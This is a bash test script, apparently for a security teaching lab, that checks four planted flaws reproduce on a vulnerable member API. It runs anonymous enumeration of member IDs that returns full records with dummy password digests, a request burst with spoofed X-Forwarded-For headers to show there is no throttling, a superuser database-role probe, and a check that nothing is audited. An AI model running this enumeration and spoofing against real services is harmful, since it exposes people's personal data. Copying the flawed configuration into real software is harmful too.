#!/usr/bin/env bash
# main（脆弱性のある構成）で、教材用に用意した4つの穴がそろって再現することを確かめる。
# 1件でも期待と違えば終了コード 1 で止まる。
set -euo pipefail

cd "$(dirname "$0")/.."
PORT="${LAB_PORT:-18340}"
BASE_URL="http://127.0.0.1:${PORT}"

TMP_DIR="$(mktemp -d)"
trap 'rm -rf "$TMP_DIR"' EXIT

psql_q() {
  docker compose exec -T db psql -U postgres -d member_portal -v ON_ERROR_STOP=1 -t -A -c "$1"
}

echo "=== [0] Waiting for service readiness (${BASE_URL}/ready) ==="
ready_ok=0
for _ in $(seq 1 40); do
  resp="$(curl -fsS -m 2 "${BASE_URL}/ready" 2>/dev/null || true)"
  if echo "$resp" | python3 -c 'import sys,json; d=json.load(sys.stdin); sys.exit(0 if d.get("service")=="jusnity-member-api-lab" and d.get("members_seeded")==8 else 1)' 2>/dev/null; then
    ready_ok=1
    break
  fi
  sleep 1
done
if [[ "$ready_ok" -ne 1 ]]; then
  echo "ERROR: jusnity-member-api-lab did not become ready on ${BASE_URL} (another service on this port, or the lab is not running)" >&2
  exit 1
fi

pre_audit="$(psql_q "SELECT count(*) FROM lab_access_audit;")"
pre_alerts="$(psql_q "SELECT count(*) FROM lab_abuse_alerts;")"
if ! [[ "$pre_audit" =~ ^[0-9]+$ && "$pre_alerts" =~ ^[0-9]+$ ]]; then
  echo "FAIL: could not read audit/alert counters (audit='${pre_audit}', alerts='${pre_alerts}')" >&2
  exit 1
fi

echo "=== [1] Layer 1+2: anonymous caller walks member numbers and receives full records ==="
for no in 1001 1002 1003 1004 1005 1006 1007 1008; do
  code="$(curl -sS -m 5 -o "$TMP_DIR/member_${no}.json" -w '%{http_code}' "${BASE_URL}/api/v1/members/${no}")"
  if [[ "$code" != "200" ]]; then
    echo "FAIL: expected HTTP 200 for anonymous GET /api/v1/members/${no} on vulnerable main, got ${code} (attack did not succeed)" >&2
    exit 1
  fi
done

python3 - "$TMP_DIR" <<'PY'
import json, pathlib, sys

tmp = pathlib.Path(sys.argv[1])
expected_email = {
    1001: "taro.yamada@example.invalid", 1002: "hanako.sato@example.invalid",
    1003: "ichiro.suzuki@example.invalid", 1004: "misaki.ito@example.invalid",
    1005: "kenta.watanabe@example.invalid", 1006: "aya.nakamura@example.invalid",
    1007: "makoto.tanaka@example.invalid", 1008: "yuko.takahashi@example.invalid",
}
for no, email in expected_email.items():
    try:
        member = json.loads((tmp / f"member_{no}.json").read_text(encoding="utf-8")).get("member")
    except Exception as exc:
        print(f"FAIL: member {no} response is not the expected JSON ({exc})", file=sys.stderr)
        sys.exit(1)
    if not isinstance(member, dict):
        print(f"FAIL: member {no} response has no 'member' object", file=sys.stderr)
        sys.exit(1)
    if member.get("member_no") != no or member.get("email") != email:
        print(f"FAIL: member {no} record mismatch: {member.get('member_no')} / {member.get('email')}", file=sys.stderr)
        sys.exit(1)
    if member.get("password_digest") != f"DEMO-DIGEST-{no}-NOT-A-REAL-HASH":
        print(f"FAIL: member {no} response does not include the dummy password digest", file=sys.stderr)
        sys.exit(1)
    if "社内メモ" not in str(member.get("staff_memo")):
        print(f"FAIL: member {no} response does not include the internal staff memo", file=sys.stderr)
        sys.exit(1)
    if len(member) != 17:
        print(f"FAIL: member {no} expected all 17 columns, got {len(member)}", file=sys.stderr)
        sys.exit(1)
print("REPRODUCED Layer 1+2: without any token, 8/8 member records were returned with all 17 columns (dummy password digest and staff memo included).")
PY

echo "=== [2] Layer 3: automated burst (60 requests, changing X-Forwarded-For) is never throttled ==="
burst_ok=0
burst_other=0
for i in $(seq 1 60); do
  no=$((1001 + (i % 8)))
  code="$(curl -sS -m 5 -o /dev/null -w '%{http_code}' -H "X-Forwarded-For: 198.51.100.${i}" "${BASE_URL}/api/v1/members/${no}")"
  if [[ "$code" == "200" ]]; then
    burst_ok=$((burst_ok + 1))
  else
    burst_other=$((burst_other + 1))
  fi
done
if [[ "$burst_ok" -ne 60 || "$burst_other" -ne 0 ]]; then
  echo "FAIL: expected 60/60 burst requests to return 200 on vulnerable main, got ok=${burst_ok} other=${burst_other}" >&2
  exit 1
fi
echo "REPRODUCED Layer 3: 60/60 automated requests returned 200 (no 429, no limit per caller)."

echo "=== [3] Layer 2 (DB side): app role is SUPERUSER and can read the dummy password digest column ==="
db_probe="$(docker compose exec -T api python3 -c '
import os, psycopg
with psycopg.connect(os.environ["DATABASE_URL"]) as conn:
    is_super = conn.execute("SELECT usesuper FROM pg_user WHERE usename = current_user").fetchone()[0]
    digest = conn.execute("SELECT password_digest FROM lab_members WHERE member_no = 1001").fetchone()[0]
print(f"{is_super}|{digest}")
')"
if [[ "$db_probe" != "True|DEMO-DIGEST-1001-NOT-A-REAL-HASH" ]]; then
  echo "FAIL: expected the app role to be superuser and able to read password_digest on vulnerable main, got '${db_probe}'" >&2
  exit 1
fi
echo "REPRODUCED Layer 2 (DB side): app role lab_app is SUPERUSER and read password_digest directly."

echo "=== [4] Layer 4: nothing was recorded and nothing was detected ==="
post_audit="$(psql_q "SELECT count(*) FROM lab_access_audit;")"
post_alerts="$(psql_q "SELECT count(*) FROM lab_abuse_alerts;")"
if [[ "$post_audit" != "$pre_audit" || "$post_alerts" != "$pre_alerts" ]]; then
  echo "FAIL: expected no new audit rows / alerts on vulnerable main (audit ${pre_audit}->${post_audit}, alerts ${pre_alerts}->${post_alerts})" >&2
  exit 1
fi
echo "REPRODUCED Layer 4: 68 data requests left 0 new audit rows and 0 alerts."
echo "ALL VULNERABILITY REPRODUCTION CHECKS PASSED"
